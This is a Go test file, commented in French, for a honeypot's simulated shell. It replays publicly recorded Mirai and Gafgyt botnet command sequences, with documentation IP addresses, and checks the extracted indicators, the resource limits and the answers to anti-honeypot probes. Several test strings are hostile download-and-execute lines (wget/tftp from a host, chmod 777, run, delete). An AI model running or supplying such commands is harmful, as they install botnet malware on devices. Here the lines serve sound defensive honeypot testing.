// SPDX-License-Identifier: LicenseRef-CMSD-1.0
// Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
// Source-Disclosed License — All rights reserved except as expressly granted.
// See LICENCE-CMSD-1.0.md for terms.

package simule

import (
	"strings"
	"testing"
)

// Textes de commandes PUBLICS (relevés de pots de miel, rapports), réécrits avec des adresses de documentation
// (RFC 5737) ; aucun binaire. Le robot doit pouvoir dérouler sa séquence et ses URL doivent être relevées.

func jouer(t *testing.T, s *Shell, lignes ...string) ([]string, []string) {
	t.Helper()
	var sorties, ioc []string
	for _, l := range lignes {
		r := s.Executer(l)
		sorties = append(sorties, r.Sortie)
		for _, i := range r.IoC {
			ioc = append(ioc, i.Genre+"="+i.Valeur)
		}
	}
	return sorties, ioc
}

func contient(t *testing.T, l []string, x string) {
	t.Helper()
	for _, v := range l {
		if strings.Contains(v, x) {
			return
		}
	}
	t.Fatalf("%q absent de %q", x, l)
}

func TestMiraiSequence(t *testing.T) {
	s := Nouveau("armv7")
	o, ioc := jouer(t, s,
		"enable", "system", "shell", "sh",
		"/bin/busybox ECCHI",
		"/bin/busybox ps; /bin/busybox ECCHI",
		"/bin/busybox cat /proc/mounts; /bin/busybox ECCHI",
		"/bin/busybox echo -e '\\x6b\\x61\\x6d\\x69/dev' > /dev/.nippon; /bin/busybox cat /dev/.nippon; /bin/busybox rm /dev/.nippon",
		"cd /tmp/; >.x; /bin/busybox cp /bin/echo dvrHelper; >dvrHelper; /bin/busybox chmod 777 dvrHelper; /bin/busybox ECCHI",
		"/bin/busybox cat /bin/echo",
		"/bin/busybox wget; /bin/busybox tftp; /bin/busybox ECCHI",
		"/bin/busybox echo -ne '\\x7f\\x45\\x4c\\x46\\x01\\x01\\x01\\x00' >> .x; /bin/busybox ECCHI",
		"./.x; ./dvrHelper telnet.loader; /bin/busybox IHCCE",
	)
	contient(t, o, "ECCHI: applet not found")
	contient(t, o, "kami/dev")
	contient(t, o, "\x7fELF\x01\x01\x01\x00")
	contient(t, o, "\x02\x00\x28\x00") // e_machine ARM, comme un vrai /bin/echo
	contient(t, o, "Usage: wget")
	contient(t, o, "IHCCE: applet not found")
	contient(t, ioc, "binaire=/tmp/.x sha256:")
	contient(t, ioc, "execution=/tmp/.x")
}

func TestGafgytWget(t *testing.T) {
	s := Nouveau("mips")
	_, ioc := jouer(t, s,
		"cd /tmp || cd /var/run || cd /mnt || cd /root || cd /; wget http://192.0.2.10/bins.sh; chmod 777 bins.sh; sh bins.sh; tftp 192.0.2.10 -c get tftp1.sh; chmod 777 tftp1.sh; sh tftp1.sh; tftpget -r tftp2.sh -g 192.0.2.10; rm -rf bins.sh tftp1.sh",
	)
	contient(t, ioc, "url=http://192.0.2.10/bins.sh")
	contient(t, ioc, "url=tftp://192.0.2.10/tftp1.sh")
	contient(t, ioc, "ip=192.0.2.10")
	contient(t, ioc, "fichier=/tmp/bins.sh")
	contient(t, ioc, "execution=/tmp/bins.sh") // faux fichier : jamais interprété comme script réel
}

func TestScriptDeposeInterprete(t *testing.T) {
	s := Nouveau("armv7")
	_, ioc := jouer(t, s,
		"cd /tmp",
		"echo 'cd /tmp; wget http://198.51.100.7:8080/x.arm7 -O a; chmod +x a; ./a' > s.sh",
		"echo 'sh s2.sh' >> s.sh; echo 'sh s.sh' > s2.sh",
		"sh s.sh",
	)
	contient(t, ioc, "script=/tmp/s.sh")
	contient(t, ioc, "url=http://198.51.100.7:8080/x.arm7")
	contient(t, ioc, "fichier=/tmp/a")
	contient(t, ioc, "execution=/tmp/a")
}

func TestOperateursEtVariables(t *testing.T) {
	s := Nouveau("armv7")
	o, _ := jouer(t, s, "false && echo non || echo oui; X=abc; echo ${X}d $X | cat; cat /nope || echo repli")
	if !strings.Contains(o[0], "oui") || strings.Contains(o[0], "non") || !strings.Contains(o[0], "abcd abc") || !strings.Contains(o[0], "repli") {
		t.Fatalf("%q", o[0])
	}
}

func TestPlafonds(t *testing.T) {
	s := Nouveau("armv7")
	gros := strings.Repeat("A", 200000)
	for i := 0; i < 20; i++ {
		s.Executer("echo " + gros + " >> /tmp/g")
	}
	if s.octets > MaxFS {
		t.Fatalf("FS dépassé : %d", s.octets)
	}
	for i := 0; i < 400; i++ {
		s.Executer("touch /tmp/f" + strings.Repeat("x", i%50) + string(rune('a'+i%26)) + "_" + strings.Repeat("y", i/26))
	}
	if len(s.fs) > MaxFichiers {
		t.Fatalf("fichiers : %d", len(s.fs))
	}
	// Récursion infinie : bornée.
	s.Executer("echo 'sh /tmp/r.sh' > /tmp/r.sh")
	s.Executer("sh /tmp/r.sh")
}

func FuzzExecuter(f *testing.F) {
	for _, x := range []string{"echo -e '\\x41' > a; cat a", "a && b || c | d > e >> f < g 2>&1", "'\"\\", "sh -c 'sh -c \"$X\"'", "${", "printf %s%b%% a \\x7f"} {
		f.Add(x)
	}
	f.Fuzz(func(t *testing.T, l string) {
		s := Nouveau("armv7")
		r := s.Executer(l)
		if len(r.Sortie) > 2*MaxSortie {
			t.Fatal("sortie non bornée")
		}
		if s.octets > MaxFS || len(s.fs) > MaxFichiers {
			t.Fatal("FS non borné")
		}
	})
}

func TestRelectureBloquants(t *testing.T) {
	s := Nouveau("armv7")
	s.Executer("dd if=/bin/echo count=4611686018427387904 bs=4") // ne panique pas
	l := "X=AAAAAAAAAAAAAAAA;" + strings.Repeat("X=$X$X$X$X$X$X$X$X;", 50)
	s.Executer(l)
	if len(s.env["X"]) > MaxValeur {
		t.Fatalf("variable non bornée : %d", len(s.env["X"]))
	}
	for i := 0; i < 200; i++ {
		s.Executer("export V" + strings.Repeat("a", i%60) + string(rune('A'+i%26)) + "=1")
	}
	if len(s.env) > MaxVariables {
		t.Fatalf("variables : %d", len(s.env))
	}
	s.Executer("printf '%s' " + strings.Repeat("Z", 4000) + " > /tmp/g; cp /tmp/g /tmp/h")
	r := s.Executer("cat" + strings.Repeat(" /tmp/g", 2000))
	if len(r.Sortie) > 2*MaxSortie {
		t.Fatalf("sortie : %d", len(r.Sortie))
	}
	r = s.Executer("echo -e 'wget http://x\\x1b[31m/\\x00a' > /tmp/s; sh /tmp/s")
	r = s.Executer("sh /tmp/s")
	for _, i := range r.IoC {
		for _, c := range []byte(i.Valeur) {
			if c < 0x20 {
				t.Fatalf("IoC non assaini : %q", i.Valeur)
			}
		}
	}
	if o := s.Executer("X=1; echo '$X' \"$X\"").Sortie; !strings.Contains(o, "$X 1") {
		t.Fatalf("guillemets simples : %q", o)
	}
}

// Sondes anti-pot-de-miel des robots (session réelle du 06/12 : « echo QZ9$((3+4)) » rendu tel quel, robot parti).
func TestSondesAntiPotDeMiel(t *testing.T) {
	cas := []struct{ ligne, attendu string }{
		{"echo QZ9$((3+4))", "QZ97\r\n"},
		{"echo $((2*(3+4)-10/3%2))", "13\r\n"},
		{"echo $((7/0))x", "x\r\n"},
		{"echo $(( ((((((((((((((((((1)))))))))))))))))) ))", "\r\n"},
		{"echo $HOME ${SHELL} $USER", "/root /bin/sh root\r\n"},
		{"false; echo $?", "1\r\n"},
		{"true; echo $?", "0\r\n"},
		{"echo $$", "1337\r\n"},
		{"echo A$(echo B)C", "ABC\r\n"},
		{"echo `whoami`", "root\r\n"},
		{"echo \"x $((1+1)) $(echo y)\"", "x 2 y\r\n"},
		{"echo '$((1+1))'", "$((1+1))\r\n"},
		{"echo -n abc", "abc"},
		{"echo -e 'a\\x41\\0102'", "aAB\r\n"},
		{"printf '%s-%d-%x\\n' a 42 255", "a-42-ff\r\n"},
		{"/bin/busybox QZXW", "QZXW: applet not found\r\n"},
		{"uname -a", "Linux localhost 3.10.14 #1 SMP PREEMPT Mon Jul 8 10:21:43 CST 2019 armv7l GNU/Linux\r\n"},
		{"cd /tmp; >.x; chmod 777 .x; ls -a .x", ".x\r\n"},
	}
	for _, c := range cas {
		if got := Nouveau("armv7").Executer(c.ligne).Sortie; got != c.attendu {
			t.Errorf("%q : %q, attendu %q", c.ligne, got, c.attendu)
		}
	}
	s := Nouveau("armv7")
	if o := s.Executer("cat /proc/mounts").Sortie; !strings.Contains(o, "/proc proc") {
		t.Errorf("/proc/mounts : %q", o)
	}
	if o := s.Executer("cat /bin/echo | head -c 20").Sortie; !strings.HasPrefix(o, "\x7fELF\x01\x01\x01") {
		t.Errorf("en-tête ELF : %q", o)
	}
	if o := s.Executer("dd bs=52 count=1 if=/bin/echo").Sortie; len(o) != 52 || o[18] != 40 {
		t.Errorf("dd 52 octets : %d", len(o))
	}
	if o := s.Executer("ls /").Sortie; !strings.Contains(o, "tmp") || !strings.Contains(o, "proc") {
		t.Errorf("ls / : %q", o)
	}
	// $(…) imbriqués : récursion bornée, jamais de blocage.
	_ = s.Executer(strings.Repeat("$(echo ", 50) + strings.Repeat(")", 50))
}

// Document en ligne (#4509) : le corps devient un fichier simulé, ses URL sont relevées à l'exécution.
func TestDocumentEnLigne(t *testing.T) {
	s := Nouveau("arm7")
	for _, l := range []string{"cat > /tmp/a.sh <<-'FIN'", "\twget http://203.0.113.4/x.arm7", "FIN"} {
		s.Executer(l)
	}
	if s.Invite() != "# " {
		t.Fatal("document en ligne non clos")
	}
	r := s.Executer("sh /tmp/a.sh")
	url := false
	for _, i := range r.IoC {
		url = url || (i.Genre == "url" && i.Valeur == "http://203.0.113.4/x.arm7")
	}
	if !url {
		t.Fatalf("%+v", r)
	}
	// Borné : un corps sans fin ne dépasse jamais MaxDocOctets.
	s.Executer("cat <<X")
	for i := 0; i < MaxDocLignes+10; i++ {
		s.Executer(strings.Repeat("a", 100))
	}
	if s.doc.corps.Len() > MaxDocOctets {
		t.Fatal("document en ligne non borné")
	}
}
